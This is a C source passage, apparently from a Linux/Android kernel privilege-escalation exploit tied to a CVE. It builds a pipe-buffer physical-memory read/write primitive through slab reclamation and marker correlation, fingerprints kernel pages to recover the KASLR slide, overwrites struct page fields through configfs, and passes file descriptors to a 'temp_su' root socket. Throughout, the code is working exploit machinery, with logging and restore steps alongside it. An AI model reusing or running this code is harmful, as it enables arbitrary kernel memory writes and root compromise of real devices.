  const size_t tail_size = ORDER3_SIZE % MM_STRUCT_SZ;
  if ((page_base & (ORDER3_SIZE - 1)) != 0 ||
      tail_size < PHYSRW_PROOF64_DELTA + sizeof(saved64) ||
      sizeof(saved_bytes) > tail_size ||
      PHYSRW_PROOF64_DELTA + sizeof(saved64) > tail_size) {
    pr_error("physrw proof has no aligned order-3 slab tail base=%016zx "
             "tail=%zu stride=%zu\n",
             page_base, tail_size, (size_t)MM_STRUCT_SZ);
    return 0;
  }

  uintptr_t proof_addr = page_base + PHYSRW_PROOF_OFF;
  uintptr_t proof64_addr = proof_addr + PHYSRW_PROOF64_DELTA;
  if (!is_direct_ptr(proof_addr) || !is_direct_ptr(proof64_addr) ||
      proof_addr < page_base || proof64_addr < proof_addr ||
      (proof_addr & ~(PAGE_SIZE - 1)) !=
          (proof64_addr & ~(PAGE_SIZE - 1)) ||
      (proof_addr & (PAGE_SIZE - 1)) + sizeof(saved_bytes) > PAGE_SIZE ||
      (proof64_addr & (PAGE_SIZE - 1)) + sizeof(saved64) > PAGE_SIZE) {
    pr_error("physrw proof tail bounds invalid addr=%016zx addr64=%016zx "
             "tail=%zu\n",
             proof_addr, proof64_addr, tail_size);
    return 0;
  }

  uintptr_t proof_page = page_to_direct(direct_to_page(proof_addr));
  uintptr_t proof64_page = page_to_direct(direct_to_page(proof64_addr));
  if (proof_page != (proof_addr & ~(PAGE_SIZE - 1)) ||
      proof64_page != (proof64_addr & ~(PAGE_SIZE - 1))) {
    pr_error("physrw proof address translation mismatch addr=%016zx "
             "page=%016zx addr64=%016zx page64=%016zx\n",
             proof_addr, proof_page, proof64_addr, proof64_page);
    return 0;
  }

  pipe_cache_gate_ok = 2;
  pr_info("physrw proof scratch addr=%016zx addr64=%016zx tail=%zu "
          "pipe_idx=%d\n",
          proof_addr, proof64_addr, tail_size, pipebuf_pipe_idx);

  /* The FOPS payload builder clears its full skb buffer before populating
   * named objects. Require this unused slab tail to still match that zeroed
   * pattern before the diagnostic makes any physical write. */
  if (kernel_read_data(fd, proof_addr, saved_bytes, sizeof(saved_bytes)) !=
          (ssize_t)sizeof(saved_bytes) ||
      memcmp(saved_bytes, expected_zero_bytes, sizeof(saved_bytes)) != 0 ||
      kernel_read_data(fd, proof64_addr, &saved64, sizeof(saved64)) !=
          (ssize_t)sizeof(saved64) ||
      saved64 != expected_zero64) {
    pr_error("physrw proof preimage rejected; expected zeroed tail bytes\n");
    return 0;
  }

  int pipe_before_ok =
      pipe_phys_read_data(fd, proof_addr, pipe_before, sizeof(pipe_before)) &&
      memcmp(pipe_before, saved_bytes, sizeof(saved_bytes)) == 0;
  if (!pipe_before_ok ||
      !pipe_phys_read_data(fd, proof64_addr, &pipe_saved64,
                           sizeof(pipe_saved64)) ||
      pipe_saved64 != saved64) {
    pr_error("physrw proof pipe read did not match saved zeroed preimage\n");
    return 0;
  }
  physrw_read_ok = 1;
  physrw_read64_before = pipe_saved64;
  physrw_read64_ok = 1;
  pr_info("physrw proof preimage matched zero pattern bytes=%zu read=%d "
          "read64=%d\n",
          sizeof(saved_bytes), pipe_before_ok, physrw_read64_ok);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("physrw-proof-preimage-ok", proof_addr,
                      proof64_addr);
#endif

  physrw_restore_attempted = 1;
  string_write_started = 1;
  physrw_write_ok = pipe_phys_write_data(fd, proof_addr, overwrite,
                                         sizeof(overwrite));
  if (!physrw_write_ok) {
    pr_error("physrw proof byte-string pipe write failed\n");
    goto restore;
  }
  if (kernel_read_data(fd, proof_addr, physrw_after_write,
                       sizeof(overwrite)) != (ssize_t)sizeof(overwrite) ||
      memcmp(physrw_after_write, overwrite, sizeof(overwrite)) != 0) {
    physrw_write_ok = 0;
    pr_error("physrw proof byte-string write readback mismatch\n");
    goto restore;
  }
  memset(physrw_readback, 0, sizeof(physrw_readback));
  if (!pipe_phys_read_data(fd, proof_addr, physrw_readback,
                           sizeof(overwrite)) ||
      memcmp(physrw_readback, overwrite, sizeof(overwrite)) != 0) {
    physrw_read_ok = 0;
    pr_error("physrw proof byte-string post-write pipe read mismatch\n");
    goto restore;
  }

  write64_started = 1;
  physrw_write64_value = PHYS64_NEXT;
  physrw_write64_ok =
      pipe_write64(fd, proof64_addr, physrw_write64_value);
  if (!physrw_write64_ok) {
    pr_error("physrw proof 64-bit pipe write failed\n");
    goto restore;
  }
  if (kernel_read_data(fd, proof64_addr, &physrw_read64_after,
                       sizeof(physrw_read64_after)) !=
          (ssize_t)sizeof(physrw_read64_after) ||
      physrw_read64_after != physrw_write64_value) {
    physrw_write64_ok = 0;
    pr_error("physrw proof 64-bit write readback mismatch\n");
    goto restore;
  }
  pipe_after64 = 0;
  if (!pipe_phys_read_data(fd, proof64_addr, &pipe_after64,
                           sizeof(pipe_after64)) ||
      pipe_after64 != physrw_write64_value) {
    physrw_read64_ok = 0;
    pr_error("physrw proof 64-bit post-write pipe read mismatch\n");
    goto restore;
  }

restore:
  if (physrw_restore_attempted) {
    if (string_write_started) {
      restore_string_ok = restore_pipe_proof_region(
          fd, proof_addr, saved_bytes, sizeof(saved_bytes), "byte-string");
    }
    if (write64_started) {
      restore64_ok = restore_pipe_proof_region(
          fd, proof64_addr, &saved64, sizeof(saved64), "u64");
    }
    physrw_restore_ok = restore_string_ok && restore64_ok;
  }

  proof_ok = physrw_read_ok && physrw_write_ok && physrw_read64_ok &&
             physrw_write64_ok && physrw_restore_attempted &&
             physrw_restore_ok;
  pr_info("physrw proof result read=%d write=%d read64=%d write64=%d "
          "restore_attempted=%d restore=%d\n",
          physrw_read_ok, physrw_write_ok, physrw_read64_ok,
          physrw_write64_ok, physrw_restore_attempted, physrw_restore_ok);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("physrw-proof-restored", physrw_restore_attempted,
                      physrw_restore_ok);
#endif
  if (!proof_ok && !errno)
    errno = EIO;
  return proof_ok;
}

int install_pipe_physrw(int fd) {
#if defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) && RMG_DIAG_UCLAMP_TRIGGER_ONLY
  (void)fd;
  pr_warning("uclamp-trigger-only guard: refusing pipe physical-RW\n");
  return 0;
#else
  if (pipebuf_page_base == 0) {
    atomic_store(&pipe_prepare_done, 0);
    atomic_store(&pipe_prepare_request, 1);
    while (!atomic_load(&pipe_prepare_done)) {
      usleep(10000);
    }
  }
  if (!run_pipe_reclaim_diagnostic(fd)) {
    pr_warning("pipe physical read/write rejected: reclaim or marker "
               "correlation gate failed; root installation skipped\n");
    return 0;
  }
  return run_pipe_physrw_scratch_proof(fd);
#endif
}

/* Fill ordinary pipes with per-pipe markers. Require both the expected slab
 * cache and a live buffer whose page contains that pipe's own marker before
 * allowing the physical read/write proof to use the candidate. */
int run_pipe_reclaim_diagnostic(int fd) {
  if (pipebuf_page_base == 0) {
    pr_error("pipe reclaim trace has no candidate order-3 page\n");
    return 0;
  }

  uintptr_t order3_base = pipebuf_page_base;
  int cache_match = pipe_reclaim_cache_gate(fd);
  uintptr_t matched_page = pipebuf_page_base;
  pipebuf_page_base = order3_base;
  if (!cache_match ||
      (matched_page & ~(ORDER3_SIZE - 1)) != order3_base) {
    pr_warning("pipe reclaim gate rejected cache_match=%d page_index=%d "
               "matched_page=%016zx order3_base=%016zx\n",
               cache_match, pipe_cache_page_index,
               matched_page, order3_base);
    return 0;
  }
  pr_info("pipe reclaim cache gate passed page=%016zx page_index=%d "
          "cache=%016llx\n",
          matched_page, pipe_cache_page_index,
          (unsigned long long)candidate_slab_cache);

  char marker[PIPE_RECLAIM];
  memset(marker, 0x61, sizeof(marker));
  int found_any = 0;
  int correlation_verified = 0;
  for (size_t i = 0; i < PIPE_RECLAIM; i++) {
    size_t len = i + 1;
    uint64_t marker_word = 0x524d475000000000ULL | (uint64_t)len;
    memcpy(marker, &marker_word, sizeof(marker_word));
    ssize_t wrote = write(pipe_fds_reclaim[i][1], marker, len);
    if (wrote != (ssize_t)len) {
      pr_warning("pipe reclaim trace write failed pipe=%zu len=%zu "
                 "ret=%zd errno=%d\n", i, len, wrote, errno);
      return 0;
    }

    size_t pipes_filled = i + 1;
    if (pipes_filled % PIPE_OBJS_PER_SLAB != 0 &&
        pipes_filled != PIPE_RECLAIM)
      continue;

    pipe_reclaim_snapshot("pipe-marker-batch", pipebuf_page_base,
                          pipes_filled);
    int found = find_pipe_buffer(fd, pipebuf_page_base);
    found_any |= found;
    uintptr_t data_page = 0;
    uint64_t observed_marker = 0;
    uint64_t expected_marker = 0;
    ssize_t marker_read = -1;
    int marker_errno = 0;
    int marker_match = 0;
    if (found && pipebuf_pipe_idx >= 0) {
      expected_marker = 0x524d475000000000ULL |
                        (uint64_t)(pipebuf_pipe_idx + 1);
      data_page = page_to_direct((uintptr_t)pipe_probe_page);
      if (is_direct_ptr(data_page)) {
        errno = 0;
        marker_read = kernel_read_data(
            fd, data_page, &observed_marker, sizeof(observed_marker));
        marker_errno = errno;
        marker_match = marker_read == (ssize_t)sizeof(observed_marker) &&
                       observed_marker == expected_marker;
      }
    }
    size_t slab_offset = found ? (size_t)(pipebuf_addr - pipebuf_page_base) : 0;
    size_t object_offset = slab_offset % PIPE_OBJECT_SIZE;
    pr_info("pipe reclaim correlation pipes=%zu found=%d matched=%d "
            "idx=%d buf=%016zx slab_off=%#zx obj_off=%#zx "
            "page=%016llx data=%016zx offset=0 ops=%016llx "
            "len=%u flags=%u private=%016llx "
            "read=%zd/%d marker=%016llx expected=%016llx "
            "scan=%d/%d/%d first_page=%016llx first_ops=%016llx "
            "first_len=%u first_flags=%u q0=%016llx q1=%016llx "
            "q2=%016llx q3=%016llx\n",
            pipes_filled, found, marker_match, pipebuf_pipe_idx,
            (size_t)pipebuf_addr, slab_offset, object_offset,
            (unsigned long long)pipe_probe_page, (size_t)data_page,
            (unsigned long long)pipe_probe_ops, pipe_probe_len,
            pipe_probe_flags, (unsigned long long)pipe_probe_private,
            marker_read, marker_errno,
            (unsigned long long)observed_marker,
            (unsigned long long)expected_marker,
            pipe_scan_vmemmap, pipe_scan_ops, pipe_scan_len,
            (unsigned long long)pipe_scan_first_page,
            (unsigned long long)pipe_scan_first_ops,
            pipe_scan_first_len, pipe_scan_first_flags,
            (unsigned long long)pipe_scan_q0,
            (unsigned long long)pipe_scan_q1,
            (unsigned long long)pipe_scan_q2,
            (unsigned long long)pipe_scan_q3);
    if (marker_match) {
      correlation_verified = 1;
      break;
    }
  }

  pr_info("pipe reclaim trace done found_any=%d correlated=%d idx=%d\n",
          found_any, correlation_verified, pipebuf_pipe_idx);
  return correlation_verified;
}

#if RMG_DIAG_PIPE_RECLAIM_TRACE
int run_pipe_reclaim_physrw_diagnostic(int fd) {
  if (!run_pipe_reclaim_diagnostic(fd))
    return 0;
  pr_info("pipe marker correlation passed; running scratch physrw proof\n");
  return run_pipe_physrw_scratch_proof(fd);
}
#endif

int run_pipe_reclaim_readonly_proof(int fd) {
  if (!run_pipe_reclaim_diagnostic(fd)) {
    pr_warning("pipe read-only proof stopped: marker correlation failed\n");
    return 0;
  }
  if (!page_base || !pipebuf_addr || pipebuf_pipe_idx < 0 ||
      pipebuf_pipe_idx >= PIPE_RECLAIM ||
      (page_base & (ORDER3_SIZE - 1)) != 0) {
    pr_error("pipe read-only proof missing aligned scratch page or "
             "correlated buffer base=%016zx buf=%016zx idx=%d\n",
             page_base, pipebuf_addr, pipebuf_pipe_idx);
    errno = ENODATA;
    return 0;
  }

  const size_t tail_size = ORDER3_SIZE % MM_STRUCT_SZ;
  if (tail_size < PHYSRW_PROOF64_DELTA + sizeof(uint64_t) ||
      sizeof(PHYS_READ_TAG) > tail_size) {
    pr_error("pipe read-only proof scratch tail too small tail=%zu\n",
             tail_size);
    errno = ERANGE;
    return 0;
  }

  uintptr_t proof_addr = page_base + PHYSRW_PROOF_OFF;
  uintptr_t proof64_addr = proof_addr + PHYSRW_PROOF64_DELTA;
  if (!is_direct_ptr(proof_addr) || !is_direct_ptr(proof64_addr) ||
      proof_addr < page_base || proof64_addr < proof_addr ||
      (proof_addr & ~(PAGE_SIZE - 1)) !=
          (proof64_addr & ~(PAGE_SIZE - 1)) ||
      (proof_addr & (PAGE_SIZE - 1)) + sizeof(PHYS_READ_TAG) > PAGE_SIZE ||
      (proof64_addr & (PAGE_SIZE - 1)) + sizeof(uint64_t) > PAGE_SIZE ||
      page_to_direct(direct_to_page(proof_addr)) !=
          (proof_addr & ~(PAGE_SIZE - 1)) ||
      page_to_direct(direct_to_page(proof64_addr)) !=
          (proof64_addr & ~(PAGE_SIZE - 1))) {
    pr_error("pipe read-only proof scratch bounds or translation invalid "
             "addr=%016zx addr64=%016zx tail=%zu\n",
             proof_addr, proof64_addr, tail_size);
    errno = EFAULT;
    return 0;
  }

  unsigned char expected_bytes[sizeof(PHYS_READ_TAG)] = {0};
  unsigned char configfs_bytes[sizeof(PHYS_READ_TAG)] = {0};
  unsigned char pipe_bytes[sizeof(PHYS_READ_TAG)] = {0};
  uint64_t expected64 = 0;
  uint64_t configfs64 = UINT64_MAX;
  uint64_t pipe64 = UINT64_MAX;

  errno = 0;
  ssize_t configfs_bytes_ret = kernel_read_data(
      fd, proof_addr, configfs_bytes, sizeof(configfs_bytes));
  int configfs_bytes_errno = errno;
  errno = 0;
  ssize_t configfs64_ret =
      kernel_read_data(fd, proof64_addr, &configfs64, sizeof(configfs64));
  int configfs64_errno = errno;
  int configfs_zero =
      configfs_bytes_ret == (ssize_t)sizeof(configfs_bytes) &&
      configfs64_ret == (ssize_t)sizeof(configfs64) &&
      memcmp(configfs_bytes, expected_bytes, sizeof(configfs_bytes)) == 0 &&
      configfs64 == expected64;
  pr_info("pipe read-only proof configfs preimage bytes=%zd/%d "
          "u64=%zd/%d zero=%d addr=%016zx addr64=%016zx\n",
          configfs_bytes_ret, configfs_bytes_errno, configfs64_ret,
          configfs64_errno, configfs_zero, proof_addr, proof64_addr);
  if (!configfs_zero) {
    pr_warning("pipe read-only proof rejected nonzero or unreadable "
               "scratch preimage; no scratch-data writes attempted\n");
    errno = EIO;
    return 0;
  }

  errno = 0;
  int pipe_bytes_ok = pipe_phys_read_data(
      fd, proof_addr, pipe_bytes, sizeof(pipe_bytes));
  int pipe_bytes_errno = errno;
  errno = 0;
  int pipe64_ok =
      pipe_phys_read_data(fd, proof64_addr, &pipe64, sizeof(pipe64));
  int pipe64_errno = errno;
  int pipe_match = pipe_bytes_ok && pipe64_ok &&
                   memcmp(pipe_bytes, configfs_bytes,
                          sizeof(pipe_bytes)) == 0 &&
                   pipe64 == configfs64;
  pr_info("pipe read-only proof result bytes_ok=%d/%d u64_ok=%d/%d "
          "match=%d scratch_data_write=0 root=0\n",
          pipe_bytes_ok, pipe_bytes_errno, pipe64_ok, pipe64_errno,
          pipe_match);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("pipe-readonly-proof-result", pipe_match,
                      pipebuf_pipe_idx);
#endif
  if (!pipe_match) {
    errno = EIO;
    return 0;
  }
  return 1;
}

#if defined(APP_PHYS_P0_ORACLE) && APP_PHYS_P0_ORACLE
static int pipe_write_full(int fd, const void *data, size_t size) {
  const unsigned char *cursor = data;
  while (size) {
    ssize_t wrote = write(fd, cursor, size);
    if (wrote <= 0) {
      return 0;
    }
    cursor += wrote;
    size -= (size_t)wrote;
  }
  return 1;
}

static int pipe_read_full(int fd, void *data, size_t size) {
  unsigned char *cursor = data;
  while (size) {
    ssize_t got = read(fd, cursor, size);
    if (got <= 0) {
      return 0;
    }
    cursor += got;
    size -= (size_t)got;
  }
  return 1;
}

static int pipe_duplicate_bytes(
    int source_fd, int holder[2], size_t size, size_t slots) {
  SYSCHK(pipe(holder));
  resize_pipe_slots(holder, slots);
  errno = 0;
  ssize_t duplicated = syscall(SYS_tee, source_fd, holder[1], size, 0);
  return duplicated == (ssize_t)size;
}

static int transfer_p0_references_to_root(int retained_pipe_index) {
  int retained_fds[] = {
    pipe_fds_reclaim[retained_pipe_index][0],
    p0_gate_holders[retained_pipe_index][0],
    reclaim_receiver_fd(),
  };
  for (size_t index = 0;
       index < sizeof(retained_fds) / sizeof(retained_fds[0]); index++) {
    if (retained_fds[index] < 0) {
      return 0;
    }
  }

  int socket_fd = socket(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0);
  if (socket_fd < 0) {
    return 0;
  }
  struct sockaddr_un address;
  memset(&address, 0, sizeof(address));
  address.sun_family = AF_UNIX;
  snprintf(address.sun_path, sizeof(address.sun_path), "%s",
           "/data/local/tmp/temp_su.sock");
  if (connect(socket_fd, (struct sockaddr *)&address, sizeof(address)) != 0) {
    close(socket_fd);
    return 0;
  }

  char allowed = 0;
  char operation = 'H';
  if (!pipe_read_full(socket_fd, &allowed, sizeof(allowed)) || allowed != 'A' ||
      !pipe_write_full(socket_fd, &operation, sizeof(operation))) {
    close(socket_fd);
    return 0;
  }

  char marker = 'P';
  struct iovec iov = {
    .iov_base = &marker,
    .iov_len = sizeof(marker),
  };
  char control[CMSG_SPACE(sizeof(retained_fds))];
  struct msghdr message;
  memset(&message, 0, sizeof(message));
  memset(control, 0, sizeof(control));
  message.msg_iov = &iov;
  message.msg_iovlen = 1;
  message.msg_control = control;
  message.msg_controllen = sizeof(control);
  struct cmsghdr *cmsg = CMSG_FIRSTHDR(&message);
  cmsg->cmsg_level = SOL_SOCKET;
  cmsg->cmsg_type = SCM_RIGHTS;
  cmsg->cmsg_len = CMSG_LEN(sizeof(retained_fds));
  memcpy(CMSG_DATA(cmsg), retained_fds, sizeof(retained_fds));
  if (sendmsg(socket_fd, &message, 0) != (ssize_t)sizeof(marker)) {
    close(socket_fd);
    return 0;
  }

  char acknowledged = 0;
  int transferred = pipe_read_full(
      socket_fd, &acknowledged, sizeof(acknowledged)) && acknowledged == 'K';
  close(socket_fd);
  return transferred;
}

static void spawn_p0_ref_keeper(int retained_pipe_index) {
  pid_t child = SYSCHK(fork());
  if (child != 0) {
    pr_info("p0 reference keeper pid=%d pipe=%d\n",
            child, retained_pipe_index);
    return;
  }
  syscall(SYS_prctl, PR_SET_PDEATHSIG, 0, 0, 0, 0);
  syscall(SYS_prctl, PR_SET_NAME, "cve43499-p0ref", 0, 0, 0);
  syscall(SYS_setsid);
  int null_fd = (int)syscall(
      SYS_openat, AT_FDCWD, "/dev/null", O_RDWR | O_CLOEXEC, 0);
  if (null_fd >= 0) {
    for (int fd = STDIN_FILENO; fd <= STDERR_FILENO; fd++) {
      if (fd != null_fd) {
        syscall(SYS_dup3, null_fd, fd, 0);
      }
    }
    if (null_fd > STDERR_FILENO) {
      syscall(SYS_close, null_fd);
    }
  }
  if (retained_pipe_index >= 0) {
    for (size_t pipe_index = 0; pipe_index < PIPE_RECLAIM; pipe_index++) {
      if ((int)pipe_index != retained_pipe_index) {
        syscall(SYS_close, pipe_fds_reclaim[pipe_index][0]);
        syscall(SYS_close, pipe_fds_reclaim[pipe_index][1]);
        syscall(SYS_close, p0_gate_holders[pipe_index][0]);
        syscall(SYS_close, p0_gate_holders[pipe_index][1]);
        continue;
      }
      syscall(SYS_close, pipe_fds_reclaim[pipe_index][1]);
      syscall(SYS_close, p0_gate_holders[pipe_index][1]);
    }
  }
  if (retained_pipe_index < 0) {
    for (;;) {
      pause();
    }
  }
  for (;;) {
    if (transfer_p0_references_to_root(retained_pipe_index)) {
      _exit(0);
    }
    usleep(10000);
  }
}

int prepare_p0_pipe_oracle(void) {
  _Static_assert(sizeof(struct user_pipe_buffer) == 0x28,
                 "unexpected pipe_buffer size");

  for (size_t pipe_index = 0; pipe_index < PIPE_RECLAIM; pipe_index++) {
    p0_gate_holders[pipe_index][0] = -1;
    p0_gate_holders[pipe_index][1] = -1;
  }
  p0_gate_holders_initialized = 1;

  pipebuf_page_base = prepare_pipe_buffer_page();
  if (!is_direct_ptr(pipebuf_page_base)) {
    return 0;
  }

  unsigned char marker[PAGE_SIZE];
  memset(marker, 0x5a, sizeof(marker));
  memcpy(marker, "RMG-P0-PIPE", 11);
  for (size_t pipe_index = 0; pipe_index < PIPE_RECLAIM; pipe_index++) {
    if (!pipe_write_full(pipe_fds_reclaim[pipe_index][1], marker,
                         sizeof(marker))) {
      return 0;
    }
  }
  pr_info("p0 pipe oracle prepared base=%016zx pipes=%d gate_slots=1\n",
          pipebuf_page_base, PIPE_RECLAIM);
  return 1;
}

int expand_p0_pipe_oracle(void) {
  unsigned char marker[PAGE_SIZE];
  memset(marker, 0x5a, sizeof(marker));
  memcpy(marker, "RMG-P0-PIPE", 11);
  for (size_t pipe_index = 0; pipe_index < PIPE_RECLAIM; pipe_index++) {
    for (size_t slot = 1; slot < PIPE_BUFFER_SLOTS; slot++) {
      if (!pipe_write_full(pipe_fds_reclaim[pipe_index][1], marker,
                           sizeof(marker))) {
        return 0;
      }
    }
  }
  pr_info("p0 pipe oracle expanded pipes=%d slots=%d\n",
          PIPE_RECLAIM, PIPE_BUFFER_SLOTS);
  return 1;
}

int verify_p0_pipe_oracle_gate(void) {
  unsigned char page[PAGE_SIZE];
  int gate_hits = 0;
  int gate_pipe_index = -1;
  int changed_pages = 0;
  for (size_t pipe_index = 0; pipe_index < PIPE_RECLAIM; pipe_index++) {
    if (!pipe_duplicate_bytes(pipe_fds_reclaim[pipe_index][0],
                              p0_gate_holders[pipe_index], PAGE_SIZE, 1)) {
      pr_warning("p0 gate tee failed pipe=%zu errno=%d\n",
                 pipe_index, errno);
      spawn_p0_ref_keeper(-1);
      return 0;
    }
    if (!pipe_read_full(pipe_fds_reclaim[pipe_index][0], page,
                        sizeof(page))) {
      spawn_p0_ref_keeper(-1);
      return 0;
    }
    size_t gate_offset = PAGE_SIZE;
    for (size_t offset = 0; offset + 18 <= PAGE_SIZE; offset++) {
      if (memcmp(page + offset, "RMG-P0-ORACLE-GATE", 18) == 0) {
        gate_offset = offset;
        break;
      }
    }
    if (gate_offset != PAGE_SIZE) {
      gate_hits++;
      gate_pipe_index = (int)pipe_index;
      pr_info("p0 gate marker pipe=%zu offset=%zu\n",
              pipe_index, gate_offset);
    } else if (memcmp(page, "RMG-P0-PIPE", 11) != 0) {
      changed_pages++;
      uint64_t words[8];
      memcpy(words, page, sizeof(words));
      pr_info("p0 gate changed pipe=%zu q0=%016llx q1=%016llx "
              "q2=%016llx q3=%016llx q4=%016llx q5=%016llx "
              "q6=%016llx q7=%016llx\n",
              pipe_index,
              (unsigned long long)words[0],
              (unsigned long long)words[1],
              (unsigned long long)words[2],
              (unsigned long long)words[3],
              (unsigned long long)words[4],
              (unsigned long long)words[5],
              (unsigned long long)words[6],
              (unsigned long long)words[7]);
    }
  }

  unsigned char marker[PAGE_SIZE];
  memset(marker, 0x5a, sizeof(marker));
  memcpy(marker, "RMG-P0-PIPE", 11);
  for (size_t pipe_index = 0; pipe_index < PIPE_RECLAIM; pipe_index++) {
    if (!pipe_write_full(pipe_fds_reclaim[pipe_index][1], marker,
                         sizeof(marker))) {
      spawn_p0_ref_keeper(-1);
      return 0;
    }
  }
  pr_info("p0 pipe gate hits=%d changed=%d\n",
          gate_hits, changed_pages);
  if (gate_hits != 0 || changed_pages != 0) {
    spawn_p0_ref_keeper(
        gate_hits == 1 && changed_pages == 0 ? gate_pipe_index : -1);
  }
  if (gate_hits == 1 && changed_pages == 0) {
    return 1;
  }
  if (gate_hits == 0 && changed_pages == 0) {
    return 0;
  }
  return -1;
}

static int p0_fingerprint_score(
    const unsigned char *page, const struct p0_fingerprint *fingerprint) {
  int score = 0;
  for (size_t index = 0; index < P0_FINGERPRINT_WORDS; index++) {
    uint64_t value = 0;
    memcpy(&value, page + p0_fingerprint_offsets[index], sizeof(value));
    if (value == fingerprint->words[index]) {
      score++;
    }
  }
  return score;
}

uintptr_t scan_p0_pipe_oracle(void) {
  unsigned char page[PAGE_SIZE];
  size_t scan_size =
      p0_fingerprint_offsets[P0_FINGERPRINT_WORDS - 1] + sizeof(uint64_t);
  uintptr_t best_slide = (uintptr_t)-1;
  int best_score = -1;
  int second_score = -1;
  int changed_pages = 0;

  for (size_t pipe_index = 0; pipe_index < PIPE_RECLAIM; pipe_index++) {
    memset(page, 0, sizeof(page));
    if (!pipe_read_full(pipe_fds_reclaim[pipe_index][0], page,
                        scan_size)) {
      pr_warning("p0 scan partial read failed pipe=%zu size=%zu errno=%d\n",
                 pipe_index, scan_size, errno);
      return (uintptr_t)-1;
    }
    if (memcmp(page, "RMG-P0-PIPE", 11) == 0) {
      continue;
    }

    changed_pages++;
    uint64_t sampled_words[P0_FINGERPRINT_WORDS];
    for (size_t word = 0; word < P0_FINGERPRINT_WORDS; word++) {
      memcpy(&sampled_words[word], page + p0_fingerprint_offsets[word],
             sizeof(sampled_words[word]));
    }
    pr_info("p0 fingerprint sample "
            "w0=%016llx w1=%016llx w2=%016llx w3=%016llx "
            "w4=%016llx w5=%016llx w6=%016llx w7=%016llx\n",
            (unsigned long long)sampled_words[0],
            (unsigned long long)sampled_words[1],
            (unsigned long long)sampled_words[2],
            (unsigned long long)sampled_words[3],
            (unsigned long long)sampled_words[4],
            (unsigned long long)sampled_words[5],
            (unsigned long long)sampled_words[6],
            (unsigned long long)sampled_words[7]);
    for (size_t index = 0;
         index < sizeof(p0_fingerprints) / sizeof(p0_fingerprints[0]);
         index++) {
      int score = p0_fingerprint_score(page, &p0_fingerprints[index]);
      if (score > best_score) {
        second_score = best_score;
        best_score = score;
        best_slide = p0_fingerprints[index].slide;
      } else if (score > second_score) {
        second_score = score;
      }
    }
    pr_info("p0 fingerprint pipe=%zu best=%d second=%d slide=%08zx\n",
            pipe_index, best_score, second_score, best_slide);
  }

  pr_info("p0 fingerprint changed=%d best=%d second=%d slide=%08zx\n",
          changed_pages, best_score, second_score, best_slide);
  if (changed_pages != 1 || best_score < 2 || best_score <= second_score) {
    return (uintptr_t)-1;
  }
  return best_slide;
}

int restore_p0_oracle_pages(int fd) {
  if (!p0_gate_page_struct && !p0_probe_page_struct) {
    return 1;
  }
  if (!p0_gate_page_struct || !p0_probe_page_struct) {
    return 0;
  }
  uintptr_t pages[] = {
    p0_gate_page_struct,
    p0_probe_page_struct,
  };
  uint64_t zero = 0;
  int restored = 1;

  for (size_t index = 0; index < sizeof(pages) / sizeof(pages[0]); index++) {
    uintptr_t compound_head = pages[index] + STRUCT_PAGE_COMPOUND_HEAD_OFF;
    uint64_t before = 0;
    uint64_t after = UINT64_MAX;
    ssize_t read_before = configfs_read_once(
        fd, compound_head, &before, sizeof(before));
    ssize_t write_ret = configfs_write_once(
        fd, compound_head, &zero, sizeof(zero));
    ssize_t read_after = configfs_read_once(
        fd, compound_head, &after, sizeof(after));
    pr_info("p0 restore page=%016zx read=%zd write=%zd verify=%zd "
            "before=%016llx after=%016llx\n",
            pages[index], read_before, write_ret, read_after,
            (unsigned long long)before, (unsigned long long)after);
    if (read_before != (ssize_t)sizeof(before) ||
        write_ret != (ssize_t)sizeof(zero) ||
        read_after != (ssize_t)sizeof(after) || after != 0) {
      restored = 0;
    }
  }
  return restored;
}
#endif
